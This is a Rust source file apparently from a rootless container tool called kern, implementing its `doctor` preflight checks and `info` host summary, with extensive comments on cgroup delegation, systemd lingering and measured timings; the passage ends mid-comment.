//! `kern doctor` - a rootless-sandbox preflight. Answers "will `kern box` work on this machine, and
//! which optional features are available?" with PASS / WARN / FAIL lines and a fix hint for each.
//!
//! It takes no privilege, and it reads rather than changes the environment (sysctls, `/proc`,
//! `/sys`, `PATH`). Three checks do more than read, and they are named here rather than discovered
//! in a trace: the userns check performs one real unprivileged-userns self-test, the scope-toll
//! check times three `systemd-run --user --scope /bin/true`, and the memory-cap check creates a
//! `kern-capprobe-<pid>` cgroup, writes THAT CHILD's own `memory.max` and removes it, because the
//! only way to answer "does a cap bind here?" is to try to make one bind. It never touches an
//! existing box's limits. The GPU check is the read-only kind: it opens no file for writing by
//! construction, and `pentest-gpu-claims.sh` case A8 confirms that against strace wherever the suite
//! runs, which so far is one x86 host. The property belongs to the code; the strace is one machine
//! agreeing with it.
//!
//! FAIL = boxes won't run; WARN = an optional feature is degraded/unavailable but the core sandbox
//! still works.

use crate::error::Error;
use crate::ui::Palette;

/// One check outcome.
enum R {
    /// message, note (may be empty). The note prints on its own dim line, exactly as the hint
    /// of a `Warn` does. It exists because it did not: a qualification that could not be a second
    /// line was written into a parenthesis on the first, and two rows reached 169 and 181 characters
    /// while every `!` row stayed under 70. The shape of the type was deciding the prose.
    Ok(String, String),
    Warn(String, String), // message, hint
    Fail(String, String),
}

impl R {
    /// A passing row whose verdict says the whole thing.
    fn ok(msg: String) -> R {
        R::Ok(msg, String::new())
    }

    /// A passing row with a qualification that belongs on its own line.
    ///
    /// The line above the note answers `doctor`'s question and is read first; the note is what a
    /// reader needs only if they are deciding something. Both were previously one line joined by a
    /// parenthesis, and that line does not fit a terminal.
    fn ok_note(msg: &str, note: &str) -> R {
        R::Ok(msg.to_string(), note.to_string())
    }
}

/// What the per-box `systemd-run --user --scope` actually costs on THIS host, and how to stop paying
/// it once per box.
///
/// kern caps directly in its own delegated `kern.slice` when it is ALREADY inside the systemd USER
/// manager's tree. A desktop session puts it there; an **SSH login does not** - sshd places the session
/// under the SYSTEM manager in a different delegation domain, and cgroup v2 will not migrate a process
/// across that boundary (the common ancestor, `user-<uid>.slice`, is not the user's to write; verified
/// on an Arduino UNO Q: creating the child cgroup and writing `memory.max` both succeed, writing the
/// pid into `cgroup.procs` is refused). So from such a session a box first asks PID 1 to move kern into
/// its own unit (`kern-boxes.service`, one `AttachProcessesToUnit`), and where that is refused kern
/// falls back to one transient scope PER BOX: either way a toll a desktop session does not pay.
///
/// The toll is MEASURED, not described, because a guess would be wrong by an order of magnitude: one
/// `systemd-run --user --scope /bin/true` costs ~4 ms on an x86 desktop, ~9 ms on a Raspberry Pi 5 and
/// ~39 ms on the UNO Q's Android kernel. Costs one process, and only on a host already paying far more
/// than that per box.
///
/// Reported as a FLOOR ("at least"), which is what it is. A box does not merely create the scope, it
/// re-execs kern inside it, so the real per-box difference is larger than the bare `systemd-run`:
/// on the UNO Q this measures 38.6 ms while the capped-minus-uncapped box gap is 58.2. Quoting the
/// bare number as though it were the whole cost would understate it by a third, in the same way the
/// cold first sample used to overstate it by 3.6x.
///
/// Read-only, as this module promises: the branch is decided from `/proc/self/cgroup`, not by calling
/// `direct_caps_available()`, which would CREATE the slice as a side effect.
fn check_scope_toll() -> R {
    // Inside `user@<uid>.service` = inside the user manager's tree = kern caps directly, no toll.
    //
    // THE SHARED PREDICATE, not a second copy of it. This read the file and did the `contains` here,
    // while `kern exec` decides whether it can join a box from the same fact: two places computing
    // one derived condition is this repository's recurring defect, and the consequence here would be
    // a doctor row that says one thing about a host while `exec` acts on another. It is still
    // read-only, which is what this function's doc promises: one `read` of `/proc/self/cgroup`, and
    // never `direct_caps_available()`, which would CREATE the slice as a side effect.
    if kern_isolation::inside_user_manager_tree() {
        return R::ok(
            "caps are set directly: a container does not wait for systemd at start".into(),
        );
    }
    if !kern_isolation::user_systemd_present() {
        // No user manager means no transient scope to pay for, which on WSL2 is why a box costs 4.2 ms
        // there WITH its cap enforced: the direct path was never optional, it was the only one.
        //
        // The same fact leaves a colima guest UNCAPPED, and this row said only the good half of it: a
        // tester read a green "no scope is paid at all" one line under a warning that caps do not
        // bind and reported the two as a contradiction. They are one fact with two consequences, so
        // say both and point at the row that decides. Deliberately still a tick and NOT a second
        // warning: the cgroup row above already carries the warning, and duplicating it would make a
        // single problem look like two. This row costs no probe, which is what its doc promises.
        return R::ok_note(
            "no systemd user manager here: a container does not wait for one at start",
            "and none is available to delegate a cap through either - whether caps bind is the \
             cgroup row above",
        );
    }
    // THREE runs, report the median, and throw the first away. A single cold sample read 34.0 ms on a
    // Raspberry Pi 5 where the warm median is 9.4: the first `systemd-run` in a session pays for the
    // user manager's own wake-up, not for the scope. Quoting the cold number would overstate the toll
    // by 3.6x, and a benchmark this row exists to justify cannot be the sloppiest number on screen.
    let once = || -> Option<f64> {
        let t0 = std::time::Instant::now();
        let ok = std::process::Command::new("systemd-run")
            .envs(kern_isolation::manager_envs())
            .args(["--user", "--scope", "--quiet", "/bin/true"])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        ok.then(|| t0.elapsed().as_secs_f64() * 1000.0)
    };
    // One message, one place. It was written twice for the two ways the timing can come back empty,
    // which is the duplicated-derived-condition rule broken in the function that measures it.
    const NO_SCOPE: &str = "caps take the best-effort path (no usable systemd --user scope)";
    if once().is_none() {
        return R::ok(NO_SCOPE.into());
    }
    let s: Vec<f64> = (0..3).filter_map(|_| once()).collect();
    if s.is_empty() {
        return R::ok(NO_SCOPE.into());
    }
    // THE RUNS STILL GATE THIS ROW; THE SORT DID NOT SURVIVE THE FIGURE. Reaching a scope four
    // times is what says one is really available here, and `s` coming back empty is the second way
    // this row does not fire. The `sort_by` that stood here existed only to take the median for
    // printing, and the printing went on 2026-09-22: a figure in an advisory line ages, cannot
    // carry its method, and is not what the reader acts on. The action is the command, and the
    // command is the same whether the toll is 4 ms or 40. Per-host numbers belong in BENCHMARKS.md,
    // beside the machine and the method, which is the only place a figure means anything.
    // ON A MAC THERE IS NOTHING TO TYPE. A command reaches the VM over ssh, in a login session; a
    // typed one keeps its terminal there and pays the move, and one with no terminal (a script, an
    // agent, the SDKs) goes through kern's launcher, already inside the tree. The advice below,
    // `systemd-run --user --scope bash`, is a shell in the VM the Mac's user never sees (measured:
    // `kern doctor` from the Mac's Terminal printed it as the one warning of a working install).
    if crate::localtls::in_the_macs_vm() {
        return mac_scope_row();
    }
    R::Warn(
        "this session is outside the systemd user manager: each container first waits for systemd"
            .into(),
        // AND THE TWO CONSEQUENCES THAT ARE NOT ABOUT SPEED, because this row is the only place they
        // are reachable. The same boundary that costs a transient scope per box also stops `kern
        // exec` joining a box's cgroup: cgroup v2 delegation containment needs write access to the
        // `cgroup.procs` of the COMMON ANCESTOR, and from outside the user manager's tree that is the
        // root cgroup. So `kern exec` refuses, and the refusal points HERE to tell the two causes
        // apart. A later pass, on WSL2 with `systemd=true`, reported that the pointer resolved
        // to a row which did not name the way through; this is that gap.
        //
        // The health probe is named for the opposite reason: it does NOT refuse, it runs outside the
        // box's caps, and its own stderr is unreadable (measured: the detached supervisor's stdout
        // and stderr are one pipe nobody reads, and the box log stays 0 bytes). A consequence that
        // cannot announce itself where it happens has to be announced where it can be read.
        // SHORT ON PURPOSE, AND HELD TO THREE FACTS. This was a 586-character paragraph carrying
        // two measurements taken on OTHER machines (`91.9 -> 35.5` on an Arduino UNO Q,
        // `11.7 -> 3.0` on a Raspberry Pi 5) and the phrase "the direct kern.slice path". Read on
        // WSL by someone who had just installed kern, that is a debug dump about somebody else's
        // hardware: the boards say nothing on Windows and the implementation detail is not
        // something the reader acts on. A doctor row says what is wrong and what to type.
        //
        // WHAT IT MUST STILL NAME are `kern exec`, `KERN_ALLOW_UNCAPPED` and the health
        // probe, and a test holds it to them. The probe's reason is the one worth remembering: it
        // does NOT refuse, it runs outside the box's caps, and its own stderr goes nowhere
        // (measured: a marker written to fd 2 inside it appears in a foreground `kern exec` and not
        // in `kern logs`, whose file stays 0 bytes). A consequence that cannot announce itself
        // where it happens has to be announced where it can be read, and this is that place.
        //
        // What was cut instead: two measurements taken on OTHER machines (an Arduino UNO Q and a
        // Raspberry Pi 5), this host's own figure, and the phrase "the direct kern.slice path".
        // The boards say nothing to someone on WSL, the figure ages and cannot carry its method,
        // and the slice is an implementation detail the reader does not act on. 640 characters to
        // about 350, with all three facts still in it.
        // UPDATED WHEN `kern exec` STOPPED REFUSING HERE. This row said "on this host `kern exec`
        // also refuses with 126", which was true for as long as the verb was lost on this host
        // class and is false now that it pays a transient scope of its own. A doctor row that
        // describes a refusal the reader will not get is worse than no row: it sends them to
        // `KERN_ALLOW_UNCAPPED` to buy their way out of a problem they do not have, and that
        // variable drops the caps.
        "every container starts a few ms later here, tens on a machine at rest. To wait only \
         once: `systemd-run --user --scope bash`, then run kern in that shell. Caps are enforced \
         either way. `kern exec` works here too, and waits once per command: the shell above \
         removes that as well. KERN_ALLOW_UNCAPPED=1 runs it without caps instead, and a \
         `--health-cmd` probe always runs outside the container's caps."
            .to_string()
            + &favordynmods_hint(),
    )
}

/// The second way through for the toll above, for every shell at once and as root: the move kern
/// asks systemd for waits for an RCU grace period, which a machine at rest stretches. MEASURED on
/// WSL2 as a user whose shell sits in `/init.scope`: the move cost 5-33 ms per box after half a
/// second of rest and about 1 ms back to back; with cgroup2 mounted `favordynmods`, 0.9-1.1 ms
/// either way, and a fork plus exit unchanged (about 660 us both ways). Named only where the kernel
/// offers the option and it is off; on WSL with how to keep it across restarts, also measured there.
fn favordynmods_hint() -> String {
    let offered = std::fs::read_to_string("/sys/kernel/cgroup/features")
        .is_ok_and(|f| f.lines().any(|l| l.trim() == "favordynmods"));
    let on = std::fs::read_to_string("/proc/self/mounts").is_ok_and(|m| {
        m.lines().any(|l| {
            let f: Vec<&str> = l.split_whitespace().collect();
            f.get(1) == Some(&"/sys/fs/cgroup")
                && f.get(2) == Some(&"cgroup2")
                && f.get(3)
                    .is_some_and(|o| o.split(',').any(|x| x == "favordynmods"))
        })
    });
    if !offered || on {
        return String::new();
    }
    let keep = if crate::commands::in_wsl() {
        " (to keep it, add `command=\"mount -o remount,favordynmods /sys/fs/cgroup\"` under \
         `[boot]` in /etc/wsl.conf)"
    } else {
        ""
    };
    format!(
        " Or, as root, make that move cheap for every shell: \
         `mount -o remount,favordynmods /sys/fs/cgroup`{keep}."
    )
}

/// Will a DETACHED box outlive the session that started it?
///
/// On a headless board this is the whole point of `-d`: ssh in, start a service, log out, expect it to
/// keep serving. It does not, by default. kern puts each box under `user@<uid>.service` (its own
/// `kern-boxes.service`, or a transient scope), and when the last session of a user without **lingering** ends, systemd stops
/// that service and every scope under it. The box dies, its `/run/user/<uid>` runtime dir (where kern's
/// registry lives) is removed with it, and the next login finds no box, no port and no `kern logs`.
///
/// Measured on a Raspberry Pi 5 on 2026-08-01: a detached box publishing `0.0.0.0:8099` was gone 20 s
/// after the last ssh session closed, with nothing left running. After `loginctl enable-linger`, the
/// same box kept serving the page to another machine with no session open at all. Same cause, and the
/// same fix, as rootless podman, which documents it for exactly this reason.
///
/// Read from `/var/lib/systemd/linger/<user>`, which is where logind records it: a file test, no
/// subprocess, on a command a user runs when something is already wrong.
fn check_linger() -> R {
    // ORDER MATTERS, and getting it wrong printed a false reason. Ask "is there a manager at all?"
    // BEFORE "am I root?": on a WSL2 distro without systemd (`/proc/1/comm` = init, no
    // `/run/systemd/system`) the root branch below answered "boxes go to the system manager", naming
    // a manager that does not exist on that host. The conclusion was right and the reason was
    // invented, which is the one thing this codebase does not do. Measured on WSL2 (kernel
    // 6.18-microsoft-standard) on 2026-08-01.
    if !kern_isolation::user_systemd_present() {
        return R::ok(
            "no systemd manager here, so nothing stops a detached container when you log out"
                .into(),
        );
    }
    // As real root kern drives the SYSTEM manager, so boxes are not under `user@<uid>.service` and
    // nothing about a login session can stop them. Decided by the SAME predicate that picks the
    // manager (`systemd_scope_mode`), not by re-deriving "am I root" here, so the two cannot drift.
    // Without this the check fired on every root host and told people to enable lingering for `root`,
    // which fixes nothing: measured on a Contabo VPS on 2026-08-01, a detached box as root was still
    // running with its port bound 30 s after every session had closed, lingering off throughout.
    if kern_isolation::systemd_scope_mode() == "--system" {
        return R::ok(
            "running as root: a detached container keeps running after you log out".into(),
        );
    }
    let Some(user) = current_username() else {
        return R::ok("could not resolve the current user name to check systemd lingering".into());
    };
    if std::path::Path::new(&format!("/var/lib/systemd/linger/{user}")).exists() {
        // LINGERING IS NECESSARY AND NOT SUFFICIENT for a stack to come back after a REBOOT, and
        // saying only the first half leaves a reader believing the second. Lingering starts the USER
        // MANAGER at boot; nothing in it starts a compose stack, because kern has no daemon that
        // owns one. The unit `kern compose <file> systemd` emits is what does, and it is the piece
        // a migration from Docker does not know it needs: there the daemon starts at boot and
        // restarts the containers itself.
        return R::ok_note(
            "detached containers keep running after you log out (systemd lingering is on)",
            "to start a compose stack again after a reboot, it needs its own unit: `kern compose \
             <file> systemd`",
        );
    }
    R::Warn(
        "detached containers STOP when you log out: systemd lingering is off".into(),
        format!(
            "fix it once per machine: `sudo loginctl enable-linger {user}`. Without it, systemd \
             ends your containers when your last session closes, and a unit from `kern compose \
             <file> systemd` does not start after a reboot"
        ),
    )
}

/// The current user's login name, from the password database via `getpwuid`. `None` if the uid has no
/// entry (a container with no `/etc/passwd`), which is a reason to say nothing rather than guess.
fn current_username() -> Option<String> {
    // SAFETY: `getpwuid` returns a pointer into a static buffer owned by libc, read before any other
    // call that could overwrite it; a NULL return is the documented "no such user" and is checked.
    unsafe {
        let pw = libc::getpwuid(libc::getuid());
        if pw.is_null() || (*pw).pw_name.is_null() {
            return None;
        }
        std::ffi::CStr::from_ptr((*pw).pw_name)
            .to_str()
            .ok()
            .map(str::to_string)
    }
}

/// Every row `doctor` will print, in order, as a value.
///
/// Split out of [`doctor`] so a test can hold the WHOLE list rather than the handful of rows that
/// happen to have their own unit test. The one property that only the whole list has is shape: a row
/// that overflows the terminal is found by reading all of them at once, and reading them one at a
/// time is how two of them reached 169 and 181 characters.
fn rows() -> Vec<R> {
    let mut results: Vec<R> = vec![
        // Who kern runs as, which decides what a box's root is on this host.
        check_identity(),
        // Core: can we create an unprivileged user namespace at all?
        check_userns(),
        check_apparmor_userns(),
        check_browser(),
        // The other mandatory-access-control system, and the one this doctor had no line for. It was
        // written and never wired in, which `-D warnings` caught as dead code on main. AppArmor is
        // named in 157 places here and SELinux was named in four, while the report that prompted it
        // came from Fedora, where AppArmor is not the LSM in force.
        check_selinux(),
        check_max_userns(),
        // Resource enforcement (cgroup v2 + delegation).
        check_cgroup(),
        check_scope_toll(),
        check_linger(),
    ];
    // Next to the cgroup rows because it qualifies them: the cap can be enforced AND a limit above it
    // can make the box stall before the cap is reached. A row only when there is something to say.
    results.extend(check_outer_memory_high());
    // Root filesystem strategy.
    results.push(check_overlay());
    // Optional feature: multi-uid mapping.
    results.push(check_uid_range());
    results.extend(check_gpu());
    results.extend(check_wsl_drive());
    results.extend(check_local_https());
    results.extend(check_pasta());
    results.extend(check_wsl_interop());
    results.extend(check_docker_link());
    results.extend(check_windows_row());
    results.extend(check_tools());
    results.push(check_duplicate_installs());
    // How full the two stores are: the disk kern's data lives on, and the (RAM) log store.
    results.extend(check_storage());
    results.push(check_store_is_private());
    results.push(check_kernel());
    results
}

pub fn doctor() -> Result<(), Error> {
    let p = Palette::detect();
    let results = rows();

    println!("{b}kern doctor{z}", b = p.b, z = p.z);
    let (mut ok, mut warn, mut fail) = (0u32, 0u32, 0u32);
    for r in &results {
        match r {
            R::Ok(m, n) => {
                ok += 1;
                println!("  {g}✔{z} {m}", g = p.g, z = p.z);
                if !n.is_empty() {
                    println!("      {d}{n}{z}", d = p.d, z = p.z);
                }
            }
            R::Warn(m, h) => {
                warn += 1;
                println!("  {y}!{z} {m}", y = p.y, z = p.z);
                if !h.is_empty() {
                    println!("      {d}{h}{z}", d = p.d, z = p.z);
                }
            }
            R::Fail(m, h) => {
                fail += 1;
                println!("  {r}✘{z} {m}", r = p.r, z = p.z);
                if !h.is_empty() {
                    println!("      {d}{h}{z}", d = p.d, z = p.z);
                }
            }
        }
    }
    println!();
    if fail == 0 {
        println!(
            "{g}ready{z} - {tally}. `kern run` will run here.",
            g = p.g,
            z = p.z,
            tally = tally(ok, warn, fail)
        );
        println!(
            "  {d}try it:{z} {b}kern run --rm alpine echo 'hello from a container'{z}",
            d = p.d,
            b = p.b,
            z = p.z
        );
    } else {
        println!(
            "{r}not ready{z} - {tally}. Fix the ✘ items above.",
            r = p.r,
            z = p.z,
            tally = tally(ok, warn, fail)
        );
    }
    Ok(())
}

/// The count clause of the verdict line, the last thing `kern doctor` says and the one a reader
/// acts on.
///
/// Two things it does that the format string it replaced did not. It INFLECTS, because `1
/// warning(s)` is the register of a form letter and this is the first command somebody runs after
/// installing. And it DROPS A ZERO rather than spelling it out: `0 warnings` is a clause whose only
/// content is that there is nothing to say, and on the happy path it was two thirds of the line.
///
/// A function, and not three `format!`s at the call site, because the three counts appear in two
/// branches and the interesting cases (no warnings, several, a blocker) cannot ALL be produced on
/// any one host: this machine has exactly one warning and no blocker, so the other shapes would
/// ship unread. Here they are asserted instead.
fn tally(ok: u32, warn: u32, fail: u32) -> String {
    let s = |n: u32| if n == 1 { "" } else { "s" };
    let mut out = String::new();
    if fail > 0 {
        out.push_str(&format!("{fail} blocker{}, ", s(fail)));
    }
    out.push_str(&format!("{ok} ok"));
    if warn > 0 {
        out.push_str(&format!(", {warn} warning{}", s(warn)));
    }
    out
}

/// `kern info` - a compact, scriptable snapshot of the runtime + host: version, arch, kernel, cgroup
/// mode, userns status, and the runtime/cache/config paths kern uses. Read-only.
pub fn info() -> Result<(), Error> {
    let p = Palette::detect();
    let row = |k: &str, v: &str| println!("{d}{k:<17}{z} {v}", d = p.d, z = p.z);
    println!("{b}kern {}{z}", kern_common::VERSION, b = p.b, z = p.z);
    row("arch", std::env::consts::ARCH);
    row(
        "kernel",
        std::fs::read_to_string("/proc/sys/kernel/osrelease")
            .map(|s| s.trim().to_string())
            .unwrap_or_else(|_| "unknown".into())
            .as_str(),
    );
    let cgroup = if std::path::Path::new("/sys/fs/cgroup/cgroup.controllers").exists() {
        "v2 (unified)"
    } else if std::path::Path::new("/sys/fs/cgroup/memory").exists() {
        "v1 (legacy - caps best-effort)"
    } else {
        "none"
    };
    row("cgroup", cgroup);
    let userns = {
        let pid = unsafe { libc::fork() };
        if pid == 0 {
            let rc = unsafe { libc::unshare(libc::CLONE_NEWUSER) };
            unsafe { libc::_exit(if rc == 0 { 0 } else { 1 }) };
        }
        let mut st = 0i32;
        crate::eintr::waitpid(pid, &mut st, 0);
        libc::WIFEXITED(st) && libc::WEXITSTATUS(st) == 0
    };
    row("userns", if userns { "enabled" } else { "DISABLED" });
    let reserved = match crate::gpu::reserved_count(std::path::Path::new("/")) {
        0 => String::new(),
        n => format!(", {n} {}", crate::gpu::RESERVED),
    };
    row("gpu", &format!("{}{reserved}", gpu_inventory()));
    // THE DEFAULTS A BOX GETS, which 0.61 made Docker's: what a reader asks first when a box
    // reaches (or cannot reach) the internet, or is killed at a memory figure. Facts of this host:
    // whether pasta is here decides the network, the RAM is the memory ceiling.
    row(
        "container network",
        if which("pasta") {
            "each has its own, with internet (pasta), as Docker's; `--network none` turns it off"
        } else {
            "no internet: pasta is not installed; install the `passt` package (`kern doctor` says \
             how)"
        },
    );
    // THE NETWORKS PREPARED AHEAD (see `netpool`): a box on the default NAT enters one whose pasta is
    // already up. Said with the count, so a reader who sees idle `__pod-holder` and `pasta` processes
    // knows what they are and how to turn them off.
    if which("pasta") {
        let (single, range, used) = crate::netpool::counts();
        row(
            "ready networks",
            &ready_networks_line(single + range, used, crate::netpool::target_setting()),
        );
    }
    // WHETHER THE TCP RULES FOR PASTA HOLD HERE (see `kern_isolation::nft`): without them, under the
    // pasta Ubuntu 24.04 ships, a closed port hangs a client until its timeout. One fork and a
    // namespace made for the question.
    if which("pasta") {
        let rules = kern_isolation::nft::probe();
        let (_, msg, _) = pasta_verdict(pasta_date(), rules.is_ok());
        let detail = match rules {
            Ok(()) => msg,
            Err(e) => format!("{msg} ({e})"),
        };
        row("pasta tcp", &detail);
    }
    // WHETHER `kern browser` CAN RUN HERE: Chromium's own sandbox makes user namespaces inside the
    // box, and Ubuntu's AppArmor restriction gives those no capability unless the kern binary runs
    // under its profile, as root too (MEASURED on the VPS). This process's own label says whether it
    // does: its boxes inherit it.
    let label = std::fs::read_to_string("/proc/self/attr/current").ok();
    row(
        "browser",
        &browser_verdict(
            read_int("/proc/sys/kernel/apparmor_restrict_unprivileged_userns"),
            label.as_deref(),
            which("pasta"),
        ),
    );
    row(
        "container memory",
        "all of this computer's RAM and swap unless you set `--memory`, as Docker's (SDK \
         sandboxes: 512 MiB, no swap)",
    );
    let api = crate::dockershim::socket_status();
    row(
        "docker API",
        api.strip_prefix("Docker API socket: ").unwrap_or(&api),
    );
    row("opensandbox API", &crate::osbshim::status_line());
    row("https", &crate::localtls::status_line());
    if let Ok(d) = crate::registry::dir() {
        if let Some(parent) = d.parent() {
            row("runtime dir", &parent.to_string_lossy());
        }
    }
    // WHERE THE DATA AND THE IMAGES ARE, from the resolver every path of kern uses, and why: the
    // XDG default or `[kern] data_dir` (a second disk, an SD card).
    let data = crate::kern_xdg_root("XDG_DATA_HOME", ".local/share");
    let cache = crate::kern_xdg_root("XDG_CACHE_HOME", ".cache");
    // EACH PART WITH WHERE ITS PLACE COMES FROM: the default (the data dir), or its own key.
    let set_by = |key: &str| crate::config::dir_setting(key).is_some();
    if let (Some(data), Some(cache)) = (data, cache) {
        // AS ROOT, the default is root's home; a server keeps container data in `/var/lib`, where
        // Docker keeps its own, and one command puts it there. Said, not done: an existing root
        // install has its images and volumes at the default place.
        // SAFETY: geteuid has no preconditions.
        let root = unsafe { libc::geteuid() } == 0;
        // AN UNREAD FILE THAT SETS THE PLACE is said here too: boxes and volumes refuse until it is
        // fixed, and "default" on this row would describe a place nothing uses.
        let unread = crate::config::unread_data_place().is_some();
        let why = if unread {
            "kern.toml cannot be read and may set where data goes: containers and volumes are \
             refused until it is fixed, `kern validate`"
        } else if set_by("data_dir") {
            "[kern] data_dir"
        } else if root {
            "default; on a server `kern config set data_dir /var/lib/kern` keeps it where Docker keeps its"
        } else {
            "default; `kern config set data_dir <path>` moves it all"
        };
        row("data dir", &format!("{} ({why})", data.display()));
        let images_why = if set_by("images_dir") {
            "[kern] images_dir"
        } else {
            "with the data dir; `kern config set images_dir <path>` for its own disk"
        };
        row("images", &format!("{} ({images_why})", cache.display()));
    }
    let volumes_why = if set_by("volumes_dir") {
        "[kern] volumes_dir"
    } else {
        "with the data dir; `--path` puts one anywhere"
    };
    row(
        "volumes",
        &format!("{} ({volumes_why})", crate::volume::volumes_dir().display()),
    );
    row("sandbox history", &crate::history::keep_line());
    // THE RETENTION SETTINGS, each with where its value comes from, so `kern config set` has a
    // place to be seen working. Facts only, like every other row: one cached config load and one
    // directory read for the build count.
    let cfg = crate::config::load_cached(None).ok();
    let k = cfg.as_ref().map(|c| &c.kern);
    // A file that does not parse is applied by nobody, and a bare "default" there would read as
    // "you set nothing" to someone who set the key and is looking for why it does not hold.
    let unparsed = cfg.is_none();
    let origin = |set: bool| {
        if unparsed {
            "default: kern.toml does not parse, see `kern validate`"
        } else if set {
            "kern.toml"
        } else {
            "default"
        }
    };
    let cap = crate::commands::boxlog::LogCap::resolve(None, None, true);
    let size_set = k.and_then(|k| k.log_max_size).is_some();
    let files_set = k.and_then(|k| k.log_max_file).is_some();
    // WHERE THEY ARE AND HOW LONG AN ENDED BOX'S STAY: on disk by default (a reboot keeps them),
    // in the runtime directory while the previous version's are still there, or where `logs_dir`
    // says; a week for an ended box unless `log_keep_ended` says otherwise, a kept box's until it is
    // removed.
    let logs_at = crate::registry::logs_dir()
        .map(|d| d.display().to_string())
        .unwrap_or_default();
    let in_runtime = crate::registry::runtime_subdir_public("logs")
        .is_ok_and(|r| r.display().to_string() == logs_at);
    let ended = match k.and_then(|k| k.log_keep_ended_s) {
        Some(s) => format!("removed {} after the container ends", period(s)),
        None => {
            "removed 7d after the container ends (default), a kept container's when you remove it"
                .to_string()
        }
    };
    let logs_where = if crate::config::dir_setting("logs_dir").is_some() {
        format!("in {logs_at} ([kern] logs_dir)")
    } else if in_runtime {
        format!("in {logs_at}, in memory: there is no data dir to keep them in")
    } else {
        format!("in {logs_at} (default, on disk: kept across reboots)")
    };
    let driver = k.and_then(|k| k.log_driver.clone());
    row(
        "log driver",
        &match driver {
            Some(d) => format!("{d} ([kern] log_driver; `--log-driver` on a container wins)"),
            None => "json-file (default; journald also writes the systemd journal: \
                     `kern config set log_driver journald` or `--log-driver journald`)"
                .to_string(),
        },
    );
    row(
        "container logs",
        &format!(
            "{} x {} files each ({}), {ended}, {logs_where}",
            crate::commands::human_bytes(cap.max_bytes),
            cap.files,
            origin(size_set || files_set)
        ),
    );
    let records = std::fs::read_dir(crate::builds::builds_dir())
        .map(|rd| rd.flatten().count())
        .unwrap_or(0);
    let kept = match k.and_then(|k| k.build_keep) {
        Some(n) => format!("the newest {n} kept (kern.toml)"),
        None => "all kept (default; `kern config set build_keep N`)".to_string(),
    };
    row("builds", &format!("{records} records, {kept}"));
    let hist = k.and_then(|k| k.sandbox_history_max_size);
    row(
        "history size",
        &format!(
            "rotates at {} ({}), two files kept",
            crate::commands::human_bytes(hist.unwrap_or(1 << 20)),
            origin(hist.is_some())
        ),
    );
    row(
        "config",
        crate::config::active_path()
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_else(|| "-".into())
            .as_str(),
    );
    Ok(())
}

/// The `ready networks` line: how many wait for a container now, how many are taken, and the switch.
/// None ready with the pool on is the state before the first container and after ten idle minutes,
/// so it says when they come back; a bare 0 would read as a fault.
fn ready_networks_line(ready: usize, used: usize, keep: usize) -> String {
    if keep == 0 {
        return "off (`kern config set net_pool 2` turns it on: containers start faster)"
            .to_string();
    }
    let back = if ready == 0 {
        format!(", {keep} more with the next container")
    } else {
        String::new()
    };
    format!(
        "{ready} ({used} in use{back}): containers start faster; about 15 MB each \
         (`kern config set net_pool 0` turns it off)"
    )
}

/// What GPUs are here, for `kern info`, and NOTHING about whether one can be granted.
///
/// THE SPLIT IS THE POINT, and it is deliberate: `info` is a sheet of facts with no verdict and no
/// remedy anywhere on it, and `doctor` is the one that says what works and why not. Answering "is
/// a grant possible" in both would put the same derived condition in two places, which is the
/// defect this repo keeps paying for, and the two would disagree on exactly the hosts where the
/// answer matters.
///
/// COSTS ONE DIRECTORY READ AND ONE FILE (on WSL2, two ioctls on `/dev/dxg`). The cards come from the same `/sys/class/drm` walk the
/// rest of this binary uses, and the version from `/sys/module/nvidia/version`, which is one small
/// sysfs read. No CDI spec is parsed, no `/dev` node is probed and no module is loaded: `info` runs
/// on every invocation a reader makes while orienting themselves, and it is not the place to pay
/// for an answer they did not ask for.
fn gpu_inventory() -> String {
    let cards = crate::gpu::detect();
    if cards.is_empty() {
        // WSL2 exposes its GPU as `/dev/dxg`, never as a DRM card: the second place a GPU can be.
        return match crate::gpu::wsl_nvidia_adapter_count(std::path::Path::new("/")) {
            Some(n) if n > 0 => format!("{n} x NVIDIA (WSL2, /dev/dxg)"),
            Some(_) => "none (WSL2: /dev/dxg lists no NVIDIA adapter)".to_string(),
            None => "none".to_string(),
        };
    }
    // Grouped by vendor so two cards of one make, which is the common shape, read as one fact.
    let mut by_vendor: std::collections::BTreeMap<String, usize> =
        std::collections::BTreeMap::new();
    for c in &cards {
        *by_vendor.entry(c.vendor.label()).or_insert(0) += 1;
    }
    let mut parts: Vec<String> = by_vendor
        .into_iter()
        .map(|(v, n)| format!("{n} x {v}"))
        .collect();
    if let Some(v) = std::fs::read_to_string("/sys/module/nvidia/version")
        .ok()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
    {
        parts.push(format!("(driver {v})"));
    }
    parts.join(" ")
}

/// Does this kernel expose the cgroup-v2 CPU **bandwidth** interface (`cpu.max`), as opposed to only
/// the weight one (`cpu.weight`)? A `cpu` entry in `cgroup.controllers` answers "can this cgroup
/// distribute CPU", not "can it cap it": without `CONFIG_CFS_BANDWIDTH` the controller is present and
/// `cpu.max` is not, so a quota silently becomes a share.
///
/// Walks this process's own chain, since the file appears on a cgroup only once its parent enables the
/// controller. Best-effort and read-only: an unreadable `/proc/self/cgroup` returns `true`, because a
/// warning we cannot substantiate is worse than none.
fn cpu_bandwidth_interface_present() -> bool {
    let Ok(raw) = std::fs::read_to_string("/proc/self/cgroup") else {
        return true;
    };
    let Some(rel) = raw
        .lines()
        .find_map(|l| l.strip_prefix("0::"))
        .map(str::trim)
    else {
        return true;
    };
    let mut dir = std::path::PathBuf::from("/sys/fs/cgroup").join(rel.trim_start_matches('/'));
    loop {
        if dir.join("cpu.max").exists() {
            return true;
        }
        if !dir.pop() || !dir.starts_with("/sys/fs/cgroup") {
            return false;
        }
    }
}

/// Actually try to create an unprivileged user namespace in a throwaway child (so a failure can't
/// affect us) - more truthful than reading any single sysctl, which varies by distro (Debian's
/// `unprivileged_userns_clone`, Ubuntu's AppArmor gate, …). Returns whether it succeeded.
/// The cost of ONE overlay mount on this kernel, in milliseconds, or `None` if it could not be
/// measured.
///
/// Worth a doctor row because "overlayfs: available" hid an order of magnitude. On an Arduino UNO Q's
/// Android kernel one `mount -t overlay` costs ~28 ms against ~0.1 ms on x86, and it is a FIXED cost:
/// measured identical with a 517-file lowerdir and with an empty one, on ext4 and on tmpfs, and five
/// consecutive mounts in the same namespace all landed within 0.4 ms of each other. A cost that ignores
/// both the content and the backing store is not work being done, and the module is already loaded, so
